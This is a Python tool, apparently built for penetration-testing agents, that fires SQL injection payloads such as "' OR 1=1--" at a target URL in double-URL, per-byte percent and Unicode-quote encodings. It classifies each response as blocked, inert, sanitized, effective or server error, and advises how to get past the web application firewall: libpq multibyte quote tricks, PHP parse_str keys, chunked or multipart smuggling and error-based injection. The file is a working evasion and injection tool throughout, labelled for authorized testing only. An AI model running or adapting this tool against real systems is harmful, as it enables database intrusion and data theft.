#!/usr/bin/env python3
"""wafstage —— WAF/过滤器「分层归因」：判断该换编码，还是该换解析器层。

【触发条件（只看观察到的形状）】
  · 请求被拦（403/406/拦截页/空结果），但**不确定是哪一层拦的**：
      - 边缘网关（envoy/nginx/Cloudflare）按自己的解码规则扫；
      - 应用预校验（`prevalidate`/`is_safe`/白名单）按自己的解码规则扫；
      - 数据库/解析器（libpq、PHP parse_str、模板引擎）又有第三套解释。
  · 同一个 payload 换几种编码后：有时 403（被拦）、有时 200 但**结果为空**
    （放行了但没生效）、有时 200 且结果变化（真打通）。

【核心判据（本工具的全部价值）】
  **"被拦住" 和 "放行但没生效" 是两个完全不同的问题，必须分开归因。**

  | 观测 | 归因 | 下一步（关键） |
  |---|---|---|
  | 403/406/拦截页 | 被**某一层**拦 | 换编码通道（还有救） |
  | 200 但正文与基线一致 | 请求到了后端，**payload 没被当语法** | **换解析器层**，不要再换编码 |
  | 200 且正文变化 | 打通了 | 收口 |
  | 200 但正文变空/变短 | 被**净化器删除**了 | 换上下文（属性/注释/宽字节），不是换编码 |
  | 5xx | 进了后端并触发异常 | 优先当 oracle 用（报错注入） |

  第二行是最容易走错的地方：实测里 agent 会在"200 但无变化"上继续换第 5、6 种编码，
  而真正该做的是换到解析器层（例如 libpq 的多字节前导字节 + 引号）。
  编码变体属于**同一个假设**，不算新证据。

【与其它工具的分工】
  · `waffp.py`   单 token 画像：哪些 token 被拦、哪些放行（黑名单面）
  · `channels.py` 提供 7 种编码通道（被本工具复用）
  · **本工具**    在"被拦"与"放行无效"之间做**归因**，并给出下一步该换什么

用法:
  wafstage.py probe --url 'http://h/api/search?q={P}' --baseline hello \
      --payload "' OR 1=1--" --benign hello_world

  wafstage.py probe --url 'http://h/api?q={P}' --payload-file payloads.txt \
      --cookie 'k=v' --json

  wafstage.py --selftest

退出码: 0 有 payload 打通 / 3 全部未打通（附归因统计）/ 1 参数错误
仅用于已授权测试。
"""
from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

# 常见拦截特征（命中即"被拦"）
_BLOCK_PATTERNS = (
    r"403\s*forbidden", r"406\s*not acceptable", r"request blocked",
    r"access denied", r"not acceptable", r"blocked by", r"waf",
    r"illegal character", r"invalid character", r"security policy",
    r"forbidden", r"拦截", r"非法字符", r"禁止",
)

# 归因结论
STAGE_EDGE = "BLOCKED"          # 被某层拦（还能换通道）
STAGE_INERT = "PASSED_INERT"    # 放行了但 payload 没被当语法 ← 该换解析器层
STAGE_DELETED = "SANITIZED"     # 放行但被删/截断 ← 该换上下文
STAGE_EFFECT = "EFFECTIVE"      # 打通（正文变化）
STAGE_ERROR = "ORACLE_5XX"      # 进了后端并报错 ← 可做报错注入
STAGE_TRANSPORT = "TRANSPORT"


def encode_variants(payload: str) -> list[tuple[str, str]]:
    """把同一个 payload 编成多种通道形态（每层解码规则不同）。"""
    out: list[tuple[str, str]] = []
    out.append(("raw", payload))
    out.append(("url", urllib.parse.quote(payload, safe="")))
    # 双重编码：边缘解一次、应用再解一次
    once = urllib.parse.quote(payload, safe="")
    out.append(("url2", urllib.parse.quote(once, safe="")))
    # 逐字节 %25XX（边缘看到 %XX 字面量，后端再解）
    out.append(("pct25", "".join("%25" + ("%02X" % ord(c)) for c in payload)))
    # 全角/兼容字符（某些过滤器只认 ASCII 引号）
    trans = str.maketrans({"'": "\u2019", '"': "\u201d"})
    out.append(("unicode", payload.translate(trans)))
    return out


def _is_blocked(status: int, body: str) -> bool:
    low = (body or "").lower()
    if status in (403, 406, 429):
        return True
    return any(re.search(p, low) for p in _BLOCK_PATTERNS)


def _fingerprint(body: str) -> tuple[int, str]:
    """正文指纹：长度 + 前 200 字符归一化（去掉数字，避免 id 干扰）。"""
    t = re.sub(r"\d+", "#", (body or "")[:2000])
    t = re.sub(r"\s+", " ", t).strip()
    return len(body or ""), t[:200]


def classify(status: int, body: str, baseline_len: int, baseline_fp: str,
             benign_len: int | None = None) -> str:
    """给出归因结论。纯函数，便于单测。"""
    if status == 0:
        return STAGE_TRANSPORT
    if _is_blocked(status, body):
        return STAGE_EDGE
    if status >= 500:
        return STAGE_ERROR
    blen, bfp = _fingerprint(body)
    # 与良性基线几乎一致 → payload 没被当语法
    if baseline_fp and bfp == baseline_fp:
        return STAGE_INERT
    # 明显变短/变空 → 被删
    if blen < max(8, baseline_len // 2):
        return STAGE_DELETED
    # 与良性探针一致 → 也没生效
    if benign_len is not None and abs(blen - benign_len) <= 2 and bfp != baseline_fp:
        return STAGE_INERT
    return STAGE_EFFECT


def _send(url_tmpl: str, value: str, *, method: str = "GET", cookie: str = "",
          data_tmpl: str = "", timeout: float = 15.0) -> tuple[int, str]:
    quoted = urllib.parse.quote(value, safe="")
    url = url_tmpl.replace("{P}", quoted)
    data = None
    headers = {"User-Agent": "Mozilla/5.0 (wafstage)"}
    if cookie:
        headers["Cookie"] = cookie
    if method.upper() == "POST":
        body = (data_tmpl or "q={P}").replace("{P}", quoted)
        data = body.encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=data, headers=headers,
                                 method="POST" if data else "GET")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return int(getattr(r, "status", 200) or 200), r.read(300_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return int(e.code), e.read(300_000).decode("utf-8", "replace")
        except Exception:
            return int(e.code), ""
    except Exception:
        return 0, ""


def probe(url: str, payloads: list[str], *, baseline: str, benign: str,
          method: str, cookie: str, data_tmpl: str) -> dict:
    b_status, b_body = _send(url, baseline, method=method, cookie=cookie, data_tmpl=data_tmpl)
    baseline_len, baseline_fp = _fingerprint(b_body)
    n_status, n_body = _send(url, benign, method=method, cookie=cookie, data_tmpl=data_tmpl)
    benign_len = len(n_body or "")

    rows = []
    for payload in payloads:
        for enc_name, enc_val in encode_variants(payload):
            st, body = _send(url, enc_val, method=method, cookie=cookie, data_tmpl=data_tmpl)
            verdict = classify(st, body, baseline_len, baseline_fp, benign_len)
            rows.append({
                "payload": payload[:80], "encoding": enc_name,
                "status": st, "verdict": verdict,
                "len": len(body or ""), "snippet": (body or "")[:120].replace("\n", " "),
            })
    return {
        "baseline": {"status": b_status, "len": baseline_len},
        "benign": {"status": n_status, "len": benign_len},
        "rows": rows,
        "summary": _summarize(rows),
    }


def _summarize(rows: list[dict]) -> dict:
    counts: dict[str, int] = {}
    for r in rows:
        counts[r["verdict"]] = counts.get(r["verdict"], 0) + 1
    advice = []
    if counts.get(STAGE_EFFECT):
        advice.append("已有 payload 打通（EFFECTIVE）：优先收口，别再加编码。")
    if counts.get(STAGE_INERT):
        advice.append(
            f"{counts[STAGE_INERT]} 条是「放行但没生效」——**该换解析器层**"
            "（例如 libpq 多字节前导字节 + 引号、PHP parse_str 键名、模板引擎语法），"
            "继续换编码属于同一个假设，不会有新结果。")
    if counts.get(STAGE_EDGE):
        advice.append(
            f"{counts[STAGE_EDGE]} 条被拦（BLOCKED）：这些还可以换通道"
            "（gzip/multipart/chunked/hpp），属真正的绕过空间。")
    if counts.get(STAGE_DELETED):
        advice.append(
            f"{counts[STAGE_DELETED]} 条被删（SANITIZED）：换上下文（属性/注释/宽字节），"
            "不是换编码。")
    if counts.get(STAGE_ERROR):
        advice.append(
            f"{counts[STAGE_ERROR]} 条进了后端并报错（5xx）：优先当报错注入/oracle 用。")
    return {"counts": counts, "advice": advice}


def _selftest() -> int:
    fails = 0

    def chk(name, cond):
        nonlocal fails
        print(f"  [{'PASS' if cond else 'FAIL'}] {name}")
        if not cond:
            fails += 1

    base_body = '{"results":[{"id":1,"title":"hello"}]}'
    blen, bfp = _fingerprint(base_body)

    chk("403=被拦", classify(403, "Forbidden", blen, bfp) == STAGE_EDGE)
    chk("406=被拦", classify(406, "Not Acceptable", blen, bfp) == STAGE_EDGE)
    chk("文案拦截", classify(200, "Illegal character in query term", blen, bfp) == STAGE_EDGE)
    chk("200 同基线=放行无效",
        classify(200, base_body, blen, bfp) == STAGE_INERT)
    chk("200 变化=打通",
        classify(200, '{"results":[{"id":1,"title":"PWNED"}]}', blen, bfp) != STAGE_INERT)
    chk("200 变空=被删", classify(200, "", blen, bfp) == STAGE_DELETED)
    chk("500=oracle", classify(500, "syntax error", blen, bfp) == STAGE_ERROR)
    chk("传输失败", classify(0, "", blen, bfp) == STAGE_TRANSPORT)

    encs = dict(encode_variants("' OR 1=1--"))
    chk("有 raw", "raw" in encs)
    chk("有 url2 双重编码", "url2" in encs and "%25" in encs["url2"])
    chk("有 pct25", "pct25" in encs and encs["pct25"].startswith("%25"))
    chk("编码后与原串不同", encs["url"] != encs["raw"])

    s = _summarize([{"verdict": STAGE_INERT}, {"verdict": STAGE_EDGE}])
    chk("INERT 建议换解析器层", any("解析器层" in a for a in s["advice"]))
    chk("EDGE 建议换通道", any("换通道" in a for a in s["advice"]))

    print(f"\n{'全部通过' if fails == 0 else f'{fails} 项失败'}")
    return 0 if fails == 0 else 1


def main(argv: list[str]) -> int:
    if "--selftest" in argv:
        return _selftest()

    ap = argparse.ArgumentParser(prog="wafstage", description="WAF 分层归因")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("probe", help="对一组 payload 做分层归因")
    p.add_argument("--url", required=True, help="含 {P} 占位")
    p.add_argument("--payload", action="append", default=[])
    p.add_argument("--payload-file", default="")
    p.add_argument("--baseline", default="hello", help="良性基线值")
    p.add_argument("--benign", default="hello_world", help="另一个良性探针")
    p.add_argument("--method", default="GET")
    p.add_argument("--cookie", default="")
    p.add_argument("--data", default="", help="POST body 模板（含 {P}）")
    p.add_argument("--json", action="store_true")
    args = ap.parse_args(argv)

    payloads = list(args.payload or [])
    if args.payload_file:
        try:
            payloads += [l.rstrip("\n") for l in open(args.payload_file, encoding="utf-8") if l.strip()]
        except Exception as e:
            print(f"payload 文件读取失败: {e}", file=sys.stderr)
            return 1
    if not payloads:
        print("至少给一个 --payload 或 --payload-file", file=sys.stderr)
        return 1

    res = probe(args.url, payloads, baseline=args.baseline, benign=args.benign,
                method=args.method, cookie=args.cookie, data_tmpl=args.data)

    if args.json:
        print(json.dumps(res, ensure_ascii=False, indent=2))
    else:
        print(f"基线 status={res['baseline']['status']} len={res['baseline']['len']} | "
              f"良性 len={res['benign']['len']}\n")
        for r in res["rows"]:
            mark = {
                STAGE_EFFECT: "打通", STAGE_EDGE: "被拦",
                STAGE_INERT: "放行无效", STAGE_DELETED: "被删",
                STAGE_ERROR: "5xx", STAGE_TRANSPORT: "不可达",
            }.get(r["verdict"], r["verdict"])
            print(f"  [{mark:5}] {r['encoding']:8} st={r['status']:3} "
                  f"len={r['len']:6} {r['payload'][:44]}")
        print()
        for a in res["summary"]["advice"]:
            print(f"  * {a}")
    return 0 if res["summary"]["counts"].get(STAGE_EFFECT) else 3


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
